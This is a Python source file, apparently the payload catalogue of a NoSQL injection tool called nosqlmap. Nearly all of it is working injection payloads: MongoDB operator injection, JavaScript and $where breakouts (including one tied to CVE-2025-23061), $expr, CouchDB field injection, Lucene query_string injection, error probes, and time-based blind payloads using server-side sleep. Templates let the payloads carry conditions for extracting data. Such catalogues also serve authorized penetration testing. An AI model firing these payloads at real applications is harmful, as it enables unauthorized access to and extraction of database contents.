"""Payload catalogue.

A boolean test is a TRUE/FALSE pair that differs only in its logic. Detection
needs the two responses to disagree, plus an anchor:
  anchor="random":   FALSE must look like a random (non-matching) value
  anchor="original": TRUE must look like the original request
"""

from __future__ import annotations

import random
import string
from dataclasses import dataclass
from typing import Callable

from nosqlmap.request import Payload


def rand_str(n: int = 8) -> str:
    return "".join(random.choices(string.ascii_lowercase, k=n))


def rand_num() -> str:
    return str(random.randint(100000, 999999))


@dataclass
class Ctx:
    orig: str
    rand: str
    num: str
    ms: int = 0

    @classmethod
    def new(cls, orig, ms: int = 0) -> "Ctx":
        return cls(orig="" if orig is None else str(orig), rand=rand_str(), num=rand_num(), ms=ms)

    @property
    def numeric(self) -> bool:
        return self.orig.lstrip("-").isdigit()


Builder = Callable[[Ctx], Payload]


@dataclass
class BoolTest:
    id: str
    title: str
    kind: str  # operator | js | where | expr
    requires: str  # object | string | sibling
    true: Builder
    false: Builder
    anchor: str = "random"
    level: int = 1
    risk: int = 1
    engine: str | None = None  # extraction engine this finding enables
    backend: str = "MongoDB"
    template: Callable[[Ctx, str], Payload] | None = None  # payload carrying a JS condition


@dataclass
class ProbeTest:
    id: str
    title: str
    requires: str
    build: Builder
    level: int = 1
    risk: int = 1


def _v(value) -> Payload:
    return Payload(value=value)


def _sib(sib: dict) -> Payload:
    return Payload(keep_value=True, sibling=sib)


# ------------------------------------------------------------ operator

OPERATOR_TESTS = [
    BoolTest("op-ne", "operator injection ($ne)", "operator", "object",
             lambda c: _v({"$ne": c.rand}), lambda c: _v({"$eq": c.rand})),
    BoolTest("op-regex", "operator injection ($regex)", "operator", "object",
             lambda c: _v({"$regex": ".*"}), lambda c: _v({"$regex": f"^{c.rand}$"}), engine="regex"),
    BoolTest("op-gt", "operator injection ($gt)", "operator", "object",
             lambda c: _v({"$gt": ""}), lambda c: _v({"$gt": "￿"})),
    BoolTest("op-nin", "operator injection ($nin/$in)", "operator", "object",
             lambda c: _v({"$nin": [c.rand]}), lambda c: _v({"$in": [c.rand]}), level=2),
    BoolTest("op-exists", "operator injection ($exists)", "operator", "object",
             lambda c: _v({"$exists": True}), lambda c: _v({"$exists": False}), level=2),
    BoolTest("op-num", "operator injection (numeric $gt/$lt)", "operator", "object",
             lambda c: _v({"$gt": -(10 ** 15)}), lambda c: _v({"$lt": -(10 ** 15)}), level=2),
]


# ---------------------------------------------- JavaScript string concat

def _js_tests() -> list[BoolTest]:
    tests = []
    for q, label, lvl in (("'", "single quote", 1), ('"', "double quote", 1), ("", "numeric", 1)):
        def base(c: Ctx, q=q) -> str:
            return c.num if q == "" else c.rand

        def orig(c: Ctx, q=q) -> str:
            return c.orig if (q or c.numeric) else c.num

        tests.append(BoolTest(
            f"js-or{label[0]}", f"JavaScript injection, OR boolean ({label})", "js", "string",
            lambda c, q=q, b=base: _v(f"{b(c)}{q} || {q}1{q}=={q}1"),
            lambda c, q=q, b=base: _v(f"{b(c)}{q} && {q}1{q}=={q}2"),
            level=lvl, engine="where",
            template=lambda c, cond, q=q, b=base: _v(f"{b(c)}{q} || ({cond}) || {q}1{q}=={q}2")))
        tests.append(BoolTest(
            f"js-and{label[0]}", f"JavaScript injection, AND boolean ({label})", "js", "string",
            lambda c, q=q, o=orig: _v(f"{o(c)}{q} && {q}1{q}=={q}1"),
            lambda c, q=q, o=orig: _v(f"{o(c)}{q} && {q}1{q}=={q}2"),
            anchor="original", level=lvl + 1, engine="where",
            template=lambda c, cond, q=q, o=orig: _v(f"{o(c)}{q} && ({cond}) && {q}1{q}=={q}1")))
        tests.append(BoolTest(
            f"js-ret{label[0]}", f"JavaScript injection, function return ({label})", "js", "string",
            lambda c, q=q, b=base: _v(f"{b(c)}{q}; return true; var d={q}1"),
            lambda c, q=q, b=base: _v(f"{b(c)}{q}; return false; var d={q}1"),
            level=lvl + 1, engine="where",
            template=lambda c, cond, q=q, b=base: _v(f"{b(c)}{q}; return ({cond}); var d={q}1")))
    return tests


JS_TESTS = _js_tests()


# ------------------------------------------------- top-level operators

SIBLING_TESTS = [
    BoolTest("expr", "$expr injection (aggregation expressions, no JavaScript needed)", "expr", "sibling",
             lambda c: _sib({"$expr": {"$eq": [1, 1]}}), lambda c: _sib({"$expr": {"$eq": [1, 2]}}),
             anchor="original", engine="expr"),
    BoolTest("where", "$where injection (server-side JavaScript)", "where", "sibling",
             lambda c: _sib({"$where": "1==1"}), lambda c: _sib({"$where": "1==2"}),
             anchor="original", engine="where",
             template=lambda c, cond: _sib({"$where": cond})),
    BoolTest("or-where", "$or-nested $where injection (Mongoose populate/sift, CVE-2025-23061)", "where", "sibling",
             lambda c: _sib({"$or": [{"$where": "1==1"}]}), lambda c: _sib({"$or": [{"$where": "1==2"}]}),
             anchor="original", level=2, engine="where",
             template=lambda c, cond: _sib({"$or": [{"$where": cond}]})),
]

# conditions on arbitrary fields next to the injected one (app passes the whole object as the filter)
FIELD_TESTS = [
    BoolTest("field-ne", "field injection (arbitrary sibling field conditions)", "field", "sibling",
             lambda c: _sib({c.rand: {"$ne": c.num}}), lambda c: _sib({c.rand: {"$eq": c.num}}),
             anchor="original", engine="field"),
    BoolTest("field-id", "field injection on _id (CouchDB Mango style string ids)", "field", "sibling",
             lambda c: _sib({"_id": {"$gt": ""}}), lambda c: _sib({"_id": {"$lt": ""}}),
             anchor="original", engine="field", backend="CouchDB"),
]


# ------------------------------------------------- Lucene / Elasticsearch

LUCENE_TESTS = [
    BoolTest("lucene-or", "Lucene query_string injection (Elasticsearch/OpenSearch/Solr)", "lucene", "string",
             lambda c: _v(f"{c.rand} OR *:*"), lambda c: _v(f"{c.rand} AND NOT *:*"),
             engine="lucene", backend="Elasticsearch", template=lambda c, cond: _v(f"{c.rand} OR ({cond})")),
    BoolTest("lucene-quoted", "Lucene query_string injection (inside a quoted phrase)", "lucene", "string",
             lambda c: _v(f'{c.rand}" OR *:* OR "{c.rand}'), lambda c: _v(f'{c.rand}" AND NOT *:* AND "{c.rand}'),
             engine="lucene", backend="Elasticsearch",
             template=lambda c, cond: _v(f'{c.rand}" OR ({cond}) OR "{c.rand}')),
]

BOOL_TESTS = OPERATOR_TESTS + JS_TESTS + SIBLING_TESTS + FIELD_TESTS + LUCENE_TESTS


# --------------------------------------------------------------- errors

ERROR_PROBES = [
    ProbeTest("err-regex", "invalid $regex", "object", lambda c: _v({"$regex": f"({c.rand}"})),
    ProbeTest("err-op", "unknown operator", "object", lambda c: _v({f"${c.rand}": 1})),
    ProbeTest("err-type", "type confusion ($in with scalar)", "object", lambda c: _v({"$in": c.rand})),
    ProbeTest("err-quote", "quote breaking", "string", lambda c: _v(f"{c.rand}'\"`{{;$")),
    ProbeTest("err-backslash", "trailing backslash", "string", lambda c: _v(f"{c.rand}\\")),
    ProbeTest("err-where", "broken $where", "sibling", lambda c: _sib({"$where": f"{c.rand}'"})),
]


# ----------------------------------------------------------------- time

def sleep_js(ms: int) -> str:
    # server-side JS runs once per document; a fresh global makes it sleep once per query
    v = f"__n{rand_str(6)}"
    return f"(!globalThis.{v}&&(globalThis.{v}=1,sleep({ms})))"


def _time_tests() -> list[BoolTest]:
    # true = delayed, false = control without delay; reuse BoolTest for the pair shape
    out = [
        BoolTest("time-where", "$where time-based blind", "where", "sibling",
                 lambda c: _sib({"$where": f"{sleep_js(c.ms)} || true"}),
                 lambda c: _sib({"$where": "true"}), risk=2, engine="where-time",
                 template=lambda c, cond: _sib({"$where": f"({cond}) ? ({sleep_js(c.ms)} || true) : true"})),
    ]
    for q, label in (("'", "single quote"), ('"', "double quote"), ("", "numeric")):
        def base(c: Ctx, q=q) -> str:
            return c.num if q == "" else c.rand
        out.append(BoolTest(
            f"time-js{label[0]}", f"JavaScript time-based blind ({label})", "js", "string",
            lambda c, q=q, b=base: _v(f"{b(c)}{q} || {sleep_js(c.ms)} || {q}1{q}=={q}2"),
            lambda c, q=q, b=base: _v(f"{b(c)}{q} || {q}1{q}=={q}2"),
            risk=2, engine="where-time",
            template=lambda c, cond, q=q, b=base: _v(f"{b(c)}{q} || (({cond}) && {sleep_js(c.ms)}) || {q}1{q}=={q}2")))
    return out


TIME_TESTS = _time_tests()


_REGISTRY = {t.id: t for t in BOOL_TESTS + TIME_TESTS}


def test_by_id(test_id: str) -> BoolTest:
    return _REGISTRY[test_id]
